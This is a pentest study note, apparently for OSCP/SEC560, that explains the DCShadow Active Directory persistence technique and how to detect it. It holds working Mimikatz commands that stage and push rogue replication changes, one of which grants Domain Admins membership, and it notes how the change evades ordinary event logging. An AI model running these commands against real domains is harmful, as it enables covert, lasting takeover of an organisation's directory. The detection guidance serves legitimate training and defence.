---
title: "Becoming a Domain Controller: DCShadow"
description: DCShadow abuses AD replication to push unauthorized changes into the directory from a rogue replication source.
topic: Domain Dominance
tags:
  - oscp
  - pentest
  - active-directory
  - domain-dominance
  - persistence
  - mimikatz
  - dcshadow
  - sec560
---

# Becoming a Domain Controller: DCShadow

> [!note] Phase
> **Domain Dominance** — **DCShadow** is the reverse of [[OSCP/06-Active-Directory/12-DCSync|DCSync]]: instead of *pulling* data from a DC, it *pushes* updates **to** a legitimate DC by temporarily posing as a replication source. The injected change can remain in AD after the rogue source disappears. Introduced by Benjamin Delpy and Vincent Le Toux at **BlueHat IL 2018**, with the Mimikatz implementation presented at [Black Hat USA 2018](https://blackhat.com/us-18/briefings.html). More intrusive than DCSync — and definitely different.

> [!quote]
> "They told me I could be anything I wanted, so I became a Domain Controller."

## How it works — the four steps

1. **Prerequisite:** obtain **Domain Administrator** rights.
2. Using Mimikatz, **temporarily register** the workstation you're on as a **DC** (creates `server` / `nTDSDSA` objects in the Configuration partition).
3. **Craft a change** to a target object that benefits you (e.g., change a sensitive account's password hash, or group membership).
4. Using Mimikatz, **trigger a replication**, which forces a legitimate DC to **commit the change** and replicate it onward to other controllers.

The "promoted" workstation is **unregistered again** afterward — it does **not** become a permanent DC. DCShadow uses the **built-in features of the Directory Replication Service**; it is **not** an exploit.

> [!important] Registration and change lifetime are separate
> Removing the rogue registration leaves any **accepted changes in place**. An unauthorized privilege change can keep granting access long after the workstation goes offline — this is what makes it a *persistence* technique, not just a one-off edit.

> [!warning] Nearly invisible in event logs
> Windows normally relies on **event logs generated on the source DC** that creates a change. Here the "source DC" doesn't really exist, so **no ordinary edit event** appears on the monitored DCs — the change seems to come from nowhere.

---

## DCShadow in action (Mimikatz)

### 1. Run in the `NT AUTHORITY\SYSTEM` context

Get a SYSTEM token with the elevate function:

```text
mimikatz # token::elevate
```

### 2. Craft the change(s)

**Example — change a user's description:**

```text
mimikatz # lsadump::dcshadow /object:"CN=Bob,OU=Users,DC=domain,DC=com" /attribute: description /value: "DCShadow was here"
```

**Example — add a user to Domain Admins** (far more impactful): set the primary group to RID **512** (Domain Admins):

```text
mimikatz # lsadump::dcshadow /object:"CN=Bob,OU=Users,DC=domain,DC=com" /attribute: primaryGroupID /value: 512
```

### 3. Push the change to the domain

Once all desired changes are staged, push them:

```text
mimikatz # lsadump::dcshadow /push
```

> [!tip] Two sessions
> In practice DCShadow runs in **two Mimikatz instances**: one as `SYSTEM` stages the object/attribute/value (steps 1–2), and a second one running as a **Domain Admin** issues `lsadump::dcshadow /push` to trigger the replication.

---

## DCSync vs. DCShadow

| Question | [[OSCP/06-Active-Directory/12-DCSync|DCSync]] | DCShadow |
| --- | --- | --- |
| Direction | **Pulls** data *from* a DC. | **Pushes** changes *to* a DC. |
| What happens to the data? | A client requests sensitive data from a DC. | A DC accepts changes from an unauthorized source. |
| What is at risk? | **Confidentiality** of directory secrets (hashes). | **Integrity** of directory objects and permissions. |
| What to establish | Which identity requested data, from where, and what it could read. | Which objects changed, where the updates originated, and how far they replicated. |

---

## Detection (for awareness)

> [!warning] Incomplete audit trail
> There may be **no ordinary edit event** on the monitored DCs because the change originated elsewhere. Registration, replication, and the resulting directory state are where the evidence lives.

| Evidence | What to check |
| --- | --- |
| **Configuration partition objects** | New/modified `server` and `nTDSDSA` objects vs. the approved DC inventory. |
| **Security events 4928 / 4929 / 4930** | A DC **adding** (4928), **removing** (4929), or **modifying** (4930) a replication source — a rogue source that appears and vanishes minutes later is the tell. |
| **Defender for Identity** | Suspicious controller-promotion / replication alerts correlated to host, account, time. |
| **Directory state** | Compare sensitive attributes/permissions and replication metadata (originating DC, change time, version) against a trusted baseline. |

Build a quick timeline from an exported Security log (`DC-Security.evtx`):

```powershell
$log = (Resolve-Path -LiteralPath '.\DC-Security.evtx' -ErrorAction Stop).Path
Get-WinEvent -FilterHashtable @{Path=$log; Id=4928,4929,4930} -Oldest |
    Format-List TimeCreated, MachineName, Id, RecordId, Message
```

Requires **detailed replication auditing** to have been enabled before the incident, and an export covering the window.

## See also

- [[OSCP/06-Active-Directory/12-DCSync|DCSync]] — the pull counterpart.
- [[OSCP/06-Active-Directory/05-Domain-Privileges-and-Replication#DCSync and DCShadow|Domain privileges and replication]]
- [[OSCP/06-Active-Directory/08-Golden-Ticket#Domain dominance and AD persistence|Golden Ticket and domain persistence]]
- [[OSCP/06-Active-Directory/11-Skeleton-Key|Skeleton Key]]
- [[OSCP/06-Active-Directory/07-Kerberos-Study-Notes#Kerberos event review|Kerberos event review]]
